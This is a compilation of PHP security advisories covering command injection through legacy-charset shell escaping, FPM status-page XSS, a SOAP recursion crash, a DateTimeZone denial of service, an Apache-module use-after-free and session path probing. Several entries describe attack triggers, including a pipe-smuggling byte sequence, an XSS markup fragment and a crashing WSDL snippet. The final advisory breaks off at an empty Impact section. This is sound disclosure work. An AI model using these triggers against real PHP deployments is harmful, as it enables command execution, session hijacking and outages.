# Repository security advisories: php/php-src (98 published)

Verbatim from GitHub API `repos/php/php-src/security-advisories` on 2026-11-12; +32 published advisories appended 2026-12-18 (Africa/Lagos).

## GHSA-626f-5vcj-8h2p — Temporary files left behind by aborted requests can fill the disk
- CVE: CVE-2024-8928 | Severity: high | CVSS: None `None` | CWE: CWE-400, CWE-459
- Published: 2026-12-17T14:14:08Z | URL: https://github.com/php/php-src/security/advisories/GHSA-626f-5vcj-8h2p
- Affected other/engine: vulnerable < 8.2.37 patched 8.2.37
- Affected other/engine: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/engine: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/engine: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/engine: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: mihailkirov, alimony, alexandre-daubois, bukka, arnaud-lb, KIKOmanasijev

### Summary

Certain abnormal request-termination paths leave PHP temporary files on disk. In the CGI, FPM and LiteSpeed SAPIs, an unauthenticated remote attacker can make request startup fail after PHP has stored uploaded files or buffered a request body. Repeating the request can exhaust disk space or available inodes.

An unauthenticated remote trigger for the hard memory limit is a denial-of-service security issue in its own right because it terminates the PHP process. This advisory covers the additional problem that temporary files survive that termination and can accumulate across replacement workers. A remotely triggerable hard timeout can have the same additional effect.

### Details

PHP writes multipart uploads to temporary files before the application script starts. It uses `upload_tmp_dir`, with a fallback to the system temporary directory. PHP also buffers non-multipart request bodies in a temporary stream, which spills to disk when it reaches 16 KiB. These files are normally removed during request shutdown.

The CGI, FPM and LiteSpeed SAPIs skip normal request shutdown when startup fails. CGI and FPM also exit the affected worker. Files already written by the request are therefore left behind.

The reported trigger is a multipart request containing one or more file parts followed by a field with a very long name or value. Parsing the later field can exceed `memory_limit` after the uploads have been written. The report reproduced this with a 35 MB field name, `post_max_size=48M` and `memory_limit=128M`.

In FPM, startup can also fail if the FastCGI connection closes while PHP writes a startup warning to it, such as a warning about an excessively nested input variable. This does not require memory exhaustion. Exploitation through an HTTP frontend requires the frontend to close the FastCGI connection and PHP to attempt the warning write.

The fix additionally handles temporary files left by PHP's hard process-exit paths. On non-thread-safe Unix-like builds, the hard timeout terminates a process that has not finished handling its execution timeout. The hard memory limit terminates the process when an ordinary allocation would exceed the limit controlled by `memory_hard_limit_percent`. On thread-safe builds, this ends every thread. Uploaded files, buffered request bodies, and files backing `tmpfile()` or `php://temp` streams can all be left behind.

The fix removes uploaded files and the buffered request body when startup fails. Before a hard timeout or hard memory limit terminates the process, PHP also removes temporary files already registered for cleanup, including those belonging to other threads. Files already moved with `move_uploaded_file()` are retained. This cleanup is best effort. A file created concurrently with process termination can remain before its path has been registered, but it has not yet received the upload or buffered request data.

### Impact

The startup vulnerability can be triggered before application code runs and does not require application credentials. The attacker needs a reachable URL handled by PHP and a request that causes startup to fail. Uploading files requires `file_uploads` to be enabled, which is the default. The memory-exhaustion trigger depends on the accepted request-body size and the memory available during parsing. The demonstrated request body was about a quarter of the configured memory limit.

In the demonstrated startup attack, the attacker supplies the data that remains on disk. PHP does not remove those files when the worker is replaced, so repeated requests can exhaust disk space or inodes and prevent PHP or other software from writing to the affected filesystem. Repeated CGI or FPM worker termination can also reduce service availability.

The hard-exit paths are security-relevant when an unauthenticated remote attacker can trigger them while temporary files exist. A remote trigger for the hard memory limit already causes process-level denial of service, particularly on thread-safe deployments where other active requests are terminated. The file leak adds persistent resource exhaustion and may affect temporary files from those other requests. Such triggers depend on the application or configuration. Examples include an input-dependent large native allocation, prolonged native processing, or a reduced `memory_hard_limit_percent` that allows request parsing itself to reach the hard limit. Temporary-file leaks caused only by trusted application code are additional cleanup bugs addressed by the same fix.

### Affected versions

Code inspection shows the startup cleanup problem was already present in PHP 4.0.6. The exact first affected release has not been established. The hard timeout was added in PHP 7.1.0. The current hard memory limit mechanism was added in PHP 8.2.35, 8.3.36, 8.4.27 and 8.5.12.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, keeping `post_max_size` and the web server's request-body limit well below `memory_limit` reduces exposure to the reported memory-exhaustion trigger. Disable `file_uploads` where uploads are not needed. These measures do not eliminate every startup-abort or hard-exit path.

Use dedicated temporary storage for `upload_tmp_dir` and, where appropriate, `sys_temp_dir` to limit the effect on other services. Periodically remove abandoned PHP temporary files using an age and ownership policy that avoids files belonging to active requests.

PHP cannot guarantee cleanup after an external process kill or crash, so periodic cleanup remains useful after the upgrade.

## GHSA-8w5p-3fr7-83xp — Shell escaping bypass with legacy charsets can lead to command injection
- CVE: CVE-2026-128988 | Severity: critical | CVSS: None `None` | CWE: CWE-78
- Published: 2026-12-17T14:14:06Z | URL: https://github.com/php/php-src/security/advisories/GHSA-8w5p-3fr7-83xp
- Affected other/ext-standard: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-standard: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-standard: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-standard: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-standard: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: 0x00000FF, mfernandezts, Yanhaoxi, AdamKorcz, ArtUkrainskiy, bukka, arnaud-lb, iliaal, nithissh7, LeizhenZhang, DshtAnger, Kushalkhemka, matyapiro31

### Summary

PHP can fail to escape shell metacharacters whose byte value is part of a valid multibyte character in the current locale. Applications that pass request-controlled data to `mail()`'s fifth argument, or use `escapeshellcmd()` before executing a shell command, may allow an unauthenticated attacker to run arbitrary commands with the privileges of the PHP process.

### Details

`php_escape_shell_cmd()` uses `php_mblen()` and the process `LC_CTYPE` to determine the length of each input character. If the locale reports a multibyte character, PHP copies all its bytes to the output and continues before checking them for shell syntax. For example, `zh_CN.gbk` can interpret `0xB5 0x7C` as one character, causing the `0x7C` pipe byte to be emitted without escaping. A POSIX shell that tokenises the command by bytes treats it as a pipeline operator.

The issue also applies when PHP and the receiving shell use different character encodings. On Windows, `php_mblen()` classifies the input through `LC_CTYPE`, but PHP subsequently converts the command using its Windows code-page handling before passing a Unicode command line to `cmd.exe`. A byte treated as a GBK trail byte during escaping can consequently become a standalone shell metacharacter during conversion. The reverse also happens on Windows. A command line that is not valid UTF-8 is converted with the ANSI code page, and when that code page is double-byte, the last byte of a UTF-8 character can take the `^` or `"` that PHP emitted after it as its trail byte. On POSIX, PHP keeps a C or UTF-8 `LC_CTYPE` unless the application calls `setlocale()`, while a locale-aware `/bin/sh` such as bash takes its charset from the environment. When that charset is GBK, GB18030, Big5 or Shift_JIS, the last byte of a UTF-8 character can act as a lead byte and take the backslash emitted by PHP as its trail byte, which leaves the following metacharacter unescaped. In an EUC-TW locale the last two bytes of a UTF-8 character can start a four-byte character that takes the backslash in the same way.

`mail()` escapes `additional_parameters`, its fifth argument, with `php_escape_shell_cmd()` unless `mail.force_extra_parameters` overrides it. PHP then appends the result unquoted to `sendmail_path` and starts the command through `popen()`. An input such as `0xB5 0x7C` followed by a command can therefore escape the intended sendmail invocation. `escapeshellcmd()` exposes the same boundary to applications that construct and execute shell command strings.

The same multibyte-copy path exists in `php_escape_shell_arg()`. Ordinary pipe or backtick bytes do not produce POSIX command injection there because the complete argument is wrapped in single quotes. The closing quote can still be lost when the shell decodes the command as GB18030 and PHP does not. A byte with the high bit set followed by a digit starts a four-byte GB18030 character, and bash takes the quote after it as part of that character, so an argument that follows is no longer quoted.

The fix no longer relies on PHP and the shell agreeing on the charset. On POSIX, a multibyte character that contains an ASCII byte is escaped byte by byte, and an empty quoted string (`''`) is placed between a byte with the high bit set and the escaping backslash, because glibc does not accept a quote as a trail byte in these charsets. `escapeshellcmd()` separates a digit that follows such a byte in the same way, as the two can start a four-byte GB18030 character that takes the byte after them. `escapeshellarg()` does this only for a digit in front of a quote, which is the only byte with a meaning inside the quoted argument. No input is discarded and the escaped command keeps its meaning for the shell.

The separator relies on the C library of the shell rejecting a quote as a trail byte. FreeBSD libc and the macOS libc before macOS 26.4 accept any byte after a lead byte in GBK, Big5, Shift_JIS and EUC locales, and macOS still does in EUC locales. On those systems PHP now drops the lead byte of a character whose trail byte cannot belong to the charset, and the fix prevents injection for a shell that reads bytes or runs in the same locale as PHP, although a locale-aware shell can reject the escaped command as a syntax error. A locale-aware shell that runs in one of these locales while PHP uses a different charset is not fully protected there, and it can still take the closing quote of `escapeshellarg()` as a trail byte. The same applies to bash in an EUC-TW locale with glibc, where the first two bytes of a four-byte character take the byte that follows them. Such a shell is only safe when PHP uses the same charset.

On Windows, characters are split with the code page that PHP uses to convert the command line for `CreateProcessW()`. Complete characters are kept and bytes that do not form a character in that code page are dropped. When PHP runs in UTF-8 mode, which is the default, and the ANSI code page is double-byte (932, 936, 949 or 950), a command line that is not valid UTF-8 is no longer converted with the ANSI code page. `popen()`, `proc_open()` and the functions built on them refuse to run it, and `escapeshellcmd()` and `escapeshellarg()` drop bytes that are not UTF-8. Scripts that pass text in a legacy encoding to commands on such systems need to set `default_charset` or `internal_encoding` to that code page, which then applies to both the escaping and the conversion. Single-byte ANSI code pages keep the previous fallback.

### Impact

Exploitation requires request-influenced data that reaches the affected escaping boundary, and a multibyte charset whose trail bytes include ASCII, such as GBK, GB18030, Big5 or a Shift_JIS-family charset, on either side of it. That is the case when the application selects such a locale with `setlocale()`. It is also the case when PHP keeps its default C or UTF-8 `LC_CTYPE` while `/bin/sh` is a locale-aware shell such as bash and inherits such a locale through `LANG`, `LC_CTYPE` or `LC_ALL`. A shell in an EUC-TW locale is exposed in the same way. On Windows it is the case when the ANSI code page is double-byte (932, 936, 949 or 950). The most direct built-in route requires an application to use the fifth argument of `mail()` with a shell-based `sendmail_path`. Applications that execute output from `escapeshellcmd()` provide another route. Systems where PHP and the shell both use a C or UTF-8 locale do not have the demonstrated trigger.

Successful exploitation runs arbitrary shell commands as the PHP or web-server user. The attacker can read or modify data accessible to that account and consume or disrupt application resources. No interaction by another user is required.

### Affected versions

The affected code was introduced by the multibyte handling added for CVE-2008-2051 and first released in PHP 5.2.6. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, use a C or UTF-8 locale both for PHP's `LC_CTYPE` and for the environment that `/bin/sh` inherits (`LANG`, `LC_CTYPE`, `LC_ALL`), and do not pass request-controlled input to `mail()`'s fifth argument. On Windows systems with a double-byte ANSI code page, also reject request data that is not valid UTF-8 before it is used in a command. Setting `mail.force_extra_parameters` to a fixed administrator-controlled value removes that input path. Prefer process APIs that accept an argument array without invoking a shell instead of constructing command strings from untrusted data.

The fixed functions still only see the string they are given. If the command text directly before an escaped value ends in a non-ASCII byte, or in such a byte and a digit, a shell that uses a different charset can combine it with the start of the value. Keep a space between non-ASCII text in the command and the escaped value.


## GHSA-jh9v-8282-q3w8 — PDO Firebird BLOB fetch can return uninitialized memory
- CVE: CVE-2026-151112 | Severity: medium | CVSS: None `None` | CWE: CWE-130, CWE-908
- Published: 2026-12-17T14:14:03Z | URL: https://github.com/php/php-src/security/advisories/GHSA-jh9v-8282-q3w8
- Affected other/ext-pdo_firebird: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-pdo_firebird: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-pdo_firebird: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-pdo_firebird: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-pdo_firebird: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: alexandre-daubois, bukka, iliaal

### Summary

PDO Firebird can return uninitialized memory of the PHP process as the value of a BLOB column. When the server announces a BLOB length and then delivers fewer bytes, or when reading the BLOB fails, the driver still returns a string of the full announced length. A malicious or compromised Firebird server, or an attacker who impersonates the server on the network path, decides how many bytes of stale heap memory the application receives in that string.

### Details

To fetch a BLOB column, the driver asks the server for the total length of the BLOB and allocates a string of that length without clearing it. It then reads the BLOB segments into the string until the announced length is reached or the server signals the end of the BLOB. The driver returned the string with the announced length, regardless of how many bytes it had received. The Firebird client library does not compare the delivered data with the announced length either.

When the server ends the BLOB early, the string starts with the bytes that were delivered and the rest is whatever the memory held before. When reading a segment fails, the driver records an error, but the string had already been set as the column value. PDO does not raise an error for a failed column read, so the application receives the row with that string in it.

The fix truncates the string to the number of bytes that were read. When reading fails, the string is freed and the column value is `NULL`.

### Impact

The attacker has to control or impersonate the Firebird server that the application connects to. No particular query is needed, because every fetch of a BLOB column goes through the affected code, including text BLOBs.

The server chooses the announced length and with it the amount of memory that is returned. The memory comes from the heap that PHP uses for request data. It can hold data of the current request and data left behind by earlier requests that the same process handled, such as query results, credentials or session data, as well as heap addresses. In a test, a BLOB announced as 200 bytes with 3 bytes delivered came back as a 200-byte string whose remaining 197 bytes included heap addresses.

The server does not receive the string. The memory reaches the attacker only when the application sends the column value somewhere the attacker can read it, for example when it writes the value back to the database or includes it in a response.

No memory is written and PHP does not crash.

### Affected versions

The driver has returned BLOB values with the announced length since PDO Firebird was first released in PHP 5.1.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, connect only to trusted Firebird servers, over a network path that an attacker cannot interfere with.

## GHSA-q8fm-p8fx-h6r6 — PHP-FPM sample status page XSS via status values inserted as HTML
- CVE: CVE-2026-150387 | Severity: medium | CVSS: None `None` | CWE: CWE-79
- Published: 2026-12-17T14:13:57Z | URL: https://github.com/php/php-src/security/advisories/GHSA-q8fm-p8fx-h6r6
- Affected other/sapi-fpm: vulnerable < 8.2.37 patched 8.2.37
- Affected other/sapi-fpm: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/sapi-fpm: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/sapi-fpm: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/sapi-fpm: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: alimony, cx-joao-cunhadasilva, bukka, arnaud-lb

### Summary

The sample real-time status page that is installed with PHP-FPM (`status.html`) inserts values from the JSON status response into the page as HTML. An unauthenticated attacker can place markup in a worker's scoreboard entry with an ordinary request and have it executed in the browser of an operator who later loads status data in that page. The attacker does not need access to the status endpoint or to the page.

### Details

PHP-FPM installs `status.html` in its data directory, and the default pool configuration refers to it as a real-time status monitoring sample web page. An operator who uses it serves the file from a web server and loads data with its Manual Refresh or Play button. By default the page then requests `/status?json&full` from its own origin and builds the pool and per-process tables from the response.

The page assigned every value from the response with `innerHTML`. The status endpoint encodes the values correctly for JSON, but `JSON.parse()` returns the original strings, and JSON encoding is not meant to neutralise HTML markup. A value such as `<img src onerror=...>` therefore became an element whose event handler ran in the page. The fixes for [CVE-2026-6735](https://github.com/php/php-src/security/advisories/GHSA-7qg2-v9fj-4mwv) and [CVE-2026-129292](https://github.com/php/php-src/security/advisories/GHSA-3mg3-cr28-46gc) escape the values for each output format of the status endpoint. They do not prevent this issue, because the JSON output is correct and the problem is in how the page uses it.

The request URI column, which includes the query string, is the most direct route. FPM keeps the query string of the last request handled by each worker, up to 511 bytes, and the value remains in the worker's scoreboard entry until it is replaced by a later request. A single request to any PHP script in the pool with markup in its query string is enough, and repeating it plants the payload on several workers. The request method, user and script columns were written to the page in the same way.

The page also inserted the whole response as HTML when it could not be parsed as JSON. In releases without the fix for CVE-2026-129292, a quote in the Basic authentication username makes the JSON response invalid, so an attacker could reach this path as well.

The fix writes all status data to the page as text, including the response that is shown after a parsing error. The status endpoint itself is not changed.

### Impact

Exploitation requires an enabled PHP-FPM status endpoint, an operator who uses the bundled `status.html` page, and a request path through which the attacker's request reaches the monitored pool. The page is not served by default. It has to be placed on a web server by the operator, and the payload runs when the operator loads status data in it. Restricting access to the status endpoint and to the page does not prevent an attacker from planting the payload through a separate application request.

Successful exploitation runs JavaScript in the origin that serves the page. It can expose the access-controlled status data, including request URIs and query strings of other clients. If the page shares an origin with the application, the script can also act with the operator's session and read data available to that origin, including cookies that are not protected by `HttpOnly`.

### Affected versions

The status page was added in PHP 5.3.9 and has inserted the status values as HTML since then. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. A copy of `status.html` that was placed in a document root is not replaced by the upgrade and has to be updated from the fixed release. Until then, do not use the bundled page, or change it to assign the status values with `textContent` instead of `innerHTML`. Serving the page from an origin that is not shared with an application limits what an injected script can reach. Other consumers of the JSON status output should likewise treat all field values as untrusted text.

## GHSA-m3cq-rxj5-32q9 — SOAP WSDL schema attribute that refers to itself can crash PHP
- CVE: CVE-2026-151055 | Severity: medium | CVSS: None `None` | CWE: CWE-674
- Published: 2026-12-17T14:13:43Z | URL: https://github.com/php/php-src/security/advisories/GHSA-m3cq-rxj5-32q9
- Affected other/ext-soap: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-soap: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-soap: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-soap: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-soap: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: kloylab, alexandre-daubois, patapik, scofaild23, bukka

### Summary

PHP's SOAP extension can exhaust the native stack while loading a WSDL document. A schema attribute that is declared at the top level with a `ref` instead of a `name` is resolved against itself without end, and the PHP process is terminated. An attacker who controls a WSDL that an application loads with `SoapClient` or `SoapServer` can crash the process handling that request.

### Details

XML Schema lets a type reuse a globally declared attribute through `<xsd:attribute ref="..."/>`. The SOAP extension records global attribute declarations while it reads the schema and resolves the references in a second pass, copying the name, type and default from the declaration that a reference points to. Before it copies them, it resolves the target declaration first.

XML Schema does not allow `ref` on a top-level attribute declaration, but the extension accepts it and treats the referenced name as the name of the declaration:

```xml
<xsd:schema targetNamespace="urn:example">
  <xsd:attribute ref="tns:A"/>
</xsd:schema>
```

The declaration is therefore stored under the same qualified name that it refers to. When the second pass looks the reference up, it finds the declaration itself and resolves it again. Nothing marks the declaration as being in progress, so the function calls itself until the stack is exhausted and the process receives `SIGSEGV`.

The declaration does not have to be used by any type, message or operation. It is reached in a schema that is embedded in the WSDL and in one that is pulled in through `xsd:import`, `xsd:include`, `xsd:redefine` or a WSDL `import`. A reference with an undeclared or missing prefix behaves the same way. The document is small and only a few levels deep, so the limits on XML nesting depth do not apply.

The fix records the attribute declarations that are being resolved and reports the error `Parsing Schema: recursive attribute 'ref' attribute` when a reference leads back to one of them. `SoapClient` raises it as a `SoapFault` and `SoapServer` answers with a SOAP fault. References from a type to a named global attribute are resolved as before.

### Impact

Exploitation requires an application that loads a WSDL whose content the attacker controls. That is the case for a malicious or compromised SOAP service whose WSDL the application consumes, for an attacker who can modify a WSDL fetched over plain HTTP in transit, and for an application that accepts a WSDL location from its users. The crash happens while the `SoapClient` or `SoapServer` object is constructed, before any SOAP call is made, and needs no credentials for the application itself.

The PHP process that loads the document is terminated and the request it was handling fails. Process managers such as PHP-FPM and Apache start a replacement worker. On thread-based deployments the other requests running in the same process fail as well. A WSDL that fails to load is never stored in the WSDL cache, so every request that loads it crashes for as long as the document is served. No memory corruption, confidentiality impact or integrity impact was observed.

### Affected versions

The self-referencing lookup has been possible since support for attribute references was added to the SOAP extension in PHP 5.0.0. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, load WSDL documents only from sources you trust and do not pass a WSDL location supplied by users to `SoapClient` or `SoapServer`. Fetch remote WSDL documents and the schemas they import over HTTPS so that they cannot be replaced in transit. Keeping a reviewed local copy of a remote service's WSDL and its imported schemas, and loading that copy, removes the dependency on the remote document.

Non-WSDL mode does not parse a schema and is not affected.

## GHSA-2cjx-4p9f-p5vq — Unbounded loop in DateTimeZone::getTransitions() can lead to denial of service
- CVE: CVE-2026-150739 | Severity: high | CVSS: None `None` | CWE: CWE-770, CWE-834
- Published: 2026-12-17T14:13:37Z | URL: https://github.com/php/php-src/security/advisories/GHSA-2cjx-4p9f-p5vq
- Affected other/ext-date: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-date: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-date: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-date: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-date: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: fereidani, derickr, bukka

### Summary

`DateTimeZone::getTransitions()` and `timezone_transitions_get()` compute the daylight saving transitions of a time zone year by year up to the requested end timestamp, without limiting the number of years. An application that passes a request-controlled timestamp to them allows an unauthenticated attacker to keep a PHP worker at full CPU load for a long time, or to make PHP reach the hard memory limit, which terminates the PHP process.

### Details

Time zone data stores explicit transitions only for a limited period, typically up to 2037. For later dates it carries a rule that describes when daylight saving time starts and ends in each year. When the requested range extends past the last stored transition, PHP applies this rule to every year from that transition up to the year of the end timestamp.

The end timestamp is taken from the caller without any limit. `PHP_INT_MAX` falls in the year 292277026596, so the loop can cover about 2.9e11 years. This has two possible outcomes.

If the start timestamp is also far in the future, every transition computed for the years before it is discarded. Nothing is allocated, so `memory_limit` does not stop the loop, and the loop does not check the execution time limit. On PHP 8.4 and later the loop ends once the whole range has been processed. The report measured about 36 million years per second, which is roughly two hours for the full range. On PHP 8.2 and 8.3 the loop counter is 32 bits wide and can never reach such an end year, so the loop does not end. On non-thread-safe Unix-like builds with a non-zero `max_execution_time`, the hard timeout terminates the process `hard_timeout` seconds after the limit expires, which is after 32 seconds with the default settings of the web SAPIs. On thread-safe builds and on Windows the loop is not interrupted.

If the start timestamp is much earlier than the end, each year adds two entries to the returned array. The loop continues after the request has exceeded `memory_limit` and keeps allocating until it reaches the hard memory limit, which is twice `memory_limit` by default. PHP then terminates the process with exit status 137. On thread-safe builds this ends every thread of the process. Only the end timestamp has to be large for this, because the start defaults to the earliest possible time. With the default `memory_limit` of 128M, an end timestamp of about 5e12 is enough, which is around the year 159000. A current Unix time expressed in microseconds is already beyond that value.

A call without arguments ends at the 32-bit maximum in 2038 and is not affected. Time zones without a daylight saving rule, such as UTC or Asia/Tokyo, are not affected either.

The fix starts the yearly computation at the year of the start timestamp when that is later than the last stored transition, so years that cannot contribute to the result are no longer processed. The loop also stops as soon as the request has exceeded `memory_limit`, so an overly long range ends with the ordinary memory limit error instead of reaching the hard limit.

### Impact

Exploitation requires an application that passes request-influenced values as the timestamp arguments of `DateTimeZone::getTransitions()` or `timezone_transitions_get()` for a time zone with a daylight saving rule. Applications that call them without arguments, or only with values they compute themselves, are not exposed. No authentication is needed beyond what the application requires to reach that call.

A large end timestamp alone terminates the PHP process in less than a second. With FPM this costs one worker per request. In thread-safe deployments, all requests served by the same process are terminated with it.

With both timestamps far in the future, each request occupies one worker at full CPU load. On non-thread-safe Unix-like builds the worker is terminated after `max_execution_time` plus `hard_timeout` seconds, so the attacker has to keep sending requests to hold the pool busy. On other builds, or when `max_execution_time` is 0, the worker stays busy for hours or indefinitely, and as many requests as there are workers make the application unavailable until PHP is restarted.

Only availability is affected. No data is disclosed or modified.

### Affected versions

The yearly computation was added to `DateTimeZone::getTransitions()` in PHP 8.1.0. Since PHP 8.1.6 and 8.2.0, transitions before the start timestamp are skipped, which made the loop without memory use possible. Termination by the hard memory limit applies from PHP 8.2.35, 8.3.36, 8.4.27 and 8.5.12, where that limit was added, and in 8.6.0. Earlier releases end such a request with the ordinary memory limit error. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. Until then, validate timestamps that originate from a request before passing them to `DateTimeZone::getTransitions()` or `timezone_transitions_get()`, and reject values outside the range the application needs, for example anything beyond the year 2100. A non-zero `max_execution_time` bounds the CPU use only on non-thread-safe Unix-like builds.

After the upgrade, a very long range still uses memory up to `memory_limit` before the request fails, so validating such input remains advisable.

## GHSA-6mvj-rw88-vq2q — PHP Apache module use-after-free during internal redirects
- CVE: CVE-2026-151113 | Severity: critical | CVSS: None `None` | CWE: CWE-416, CWE-1265
- Published: 2026-12-17T14:13:34Z | URL: https://github.com/php/php-src/security/advisories/GHSA-6mvj-rw88-vq2q
- Affected other/sapi-apache2handler: vulnerable < 8.2.37 patched 8.2.37
- Affected other/sapi-apache2handler: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/sapi-apache2handler: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/sapi-apache2handler: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/sapi-apache2handler: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: notr1ch, bukka, arnaud-lb, n132, aquat1ca

### Summary

PHP running as an Apache module can start and shut down a second PHP request while an earlier request is still active. The nested shutdown frees memory and request state that the first request continues to use. An unauthenticated attacker who can trigger this reentry can cause denial of service and potentially execute arbitrary code with the worker's privileges.

The demonstrated command-execution path uses a malformed multipart request and a local PHP-backed `ErrorDocument 400`. This issue affects the `apache2handler` SAPI, commonly called `mod_php`. PHP-FPM and PHP-CGI do not use the affected in-process Apache request lifecycle.

### Details

Apache can internally redirect a request to another handler while a module is reading the request body or sending its response. PHP's Apache handler did not consistently distinguish an ordinary include-style subrequest from a redirect that would start a new PHP request lifecycle.

For the most direct demonstrated trigger, Apache is configured with a local error document handled by PHP, for example:

```apache
ErrorDocument 400 /err.php
```

An attacker sends a chunked `multipart/form-data` POST to a reachable PHP script. An invalid chunk-size line makes Apache generate HTTP 400 while PHP is still parsing the multipart body during request startup. Apache's internal redirect enters the PHP handler again. The second request's shutdown frees the request heap and clears shared SAPI state, including `SG(server_context)`. Control then returns to the first multipart parser, which reads and writes through stale pointers to its buffers, strings and hash tables.

Further investigation demonstrated command execution through attacker-controlled reuse of the freed multipart state. The application does not need to provide any code-execution functionality.

The underlying lifecycle problem is broader than malformed uploads or status 400. A PHP-backed `ErrorDocument 500` can reenter PHP when Apache rejects an invalid response header while the original script is running. An application that copies attacker-controlled bytes into a response header can expose that path. Memory corruption was also reproduced when the rejection occurs during `virtual()`. Apache modules can issue other internal redirects while PHP is active, including a `mod_cache` retry of an uncacheable 304 response. These paths require their own reachable trigger. Merely configuring a PHP error document for an arbitrary status does not establish exploitability. The historical handling of 413 is different, and no code-execution chain through 413 was demonstrated.

The fix tracks the complete lifetime of the active PHP request and never starts another PHP request inside it. When reading the request body fails before the response has started, PHP discards the output of the failed request and returns the error to Apache after the request has shut down, so that Apache runs the error document at that point. Other redirects that reach PHP while a request is active are deferred, the output belonging to the replaced response is discarded, and the redirected handler runs after the active request has shut down. If reading the request body fails after the response has started, Apache ends the response and PHP discards the output written after it. Ordinary PHP subrequests continue to run as includes and retain the outer request's bailout target. Successful redirects, including cache retries, do not falsely mark the connection aborted.

### Impact

The multipart attack requires Apache to run PHP in-process, a reachable PHP URL with multipart parsing enabled, and an effective local `ErrorDocument 400` that reaches PHP. The malformed framing must reach Apache while PHP is reading the body. A front end that rejects or normalises that framing prevents this particular trigger. No authenticated session, upload form, attacker-controlled PHP script, or application call to `virtual()` is required.

One unauthenticated request can terminate the worker. Repeated crashes can disrupt service, and interrupted uploads can leave temporary files behind. Command execution has been demonstrated with known runtime addresses. The multipart chain is one way to exploit the underlying memory corruption, and other exploitation paths are likely to exist. A complete remote exploit is considered feasible. The demonstrated approach still needs a suitable ASLR bypass, while a different exploitation chain may have different requirements. Exploitation details can vary with the PHP build and server configuration.

### Affected versions

The handler has started a second request for redirects that carry an error status since PHP 4.4.1 and PHP 5.0.5. This is based on code inspection.

### Mitigation

Upgrade to the fixed release for your PHP branch when it becomes available. As a temporary workaround for the demonstrated ErrorDocument paths, use Apache's built-in or static error responses instead of PHP-backed local handlers, for example `ErrorDocument 400 default` and `ErrorDocument 500 default`. Check inherited configuration and rewrites so that the selected error response does not reach `mod_php`. See Apache's [ErrorDocument documentation](https://httpd.apache.org/docs/2.4/mod/core.html#errordocument).

This workaround does not address every possible internal redirect from an Apache module. Moving PHP execution to PHP-FPM removes the affected in-process lifecycle. Process hardening may make exploitation harder, but does not correct the request-lifecycle flaw.


## GHSA-8mvj-9vcm-2r68 — Session files handler leaks path existence in strict mode
- CVE: CVE-2026-150728 | Severity: medium | CVSS: None `None` | CWE: CWE-23, CWE-204
- Published: 2026-12-17T14:13:31Z | URL: https://github.com/php/php-src/security/advisories/GHSA-8mvj-9vcm-2r68
- Affected other/ext-session: vulnerable < 8.2.37 patched 8.2.37
- Affected other/ext-session: vulnerable >= 8.3.0, < 8.3.38 patched 8.3.38
- Affected other/ext-session: vulnerable >= 8.4.0, < 8.4.29 patched 8.4.29
- Affected other/ext-session: vulnerable >= 8.5.0, < 8.5.14 patched 8.5.14
- Affected other/ext-session: vulnerable >= 8.6.0, < 8.6.1 patched 8.6.1
- Credits: thg2k, alexandre-daubois, arnaud-lb, bukka

### Summary

When PHP uses the built-in files session handler with `session.use_strict_mode` enabled, an unauthenticated remote attacker can use a crafted session ID to determine whether a path outside the session directory exists. Exploitation requires a known, traversable directory whose name begins with `sess_` in the session storage location.

### Details

Strict mode checks whether a supplied session ID already exists before accepting it. The files handler builds a filename from `session.save_path`, the `sess_` prefix, and the supplied ID. It checks that path before validating the characters in the ID, so a value containing directory traversal sequences can make the existence check reach outside the configured session directory.

When the probed path exists, PHP keeps the supplied ID and subsequently rejects it while opening the session file. When the path does not exist, PHP creates a new session ID. An attacker can distinguish these cases through the response, including whether PHP sends a new session cookie. The ordinary session-file open operation already rejects traversal characters, so this route does not expose file contents.

The fix validates the ID before the files handler builds a path. Invalid IDs are rejected consistently, regardless of whether the attacker-selected path exists.

### Impact

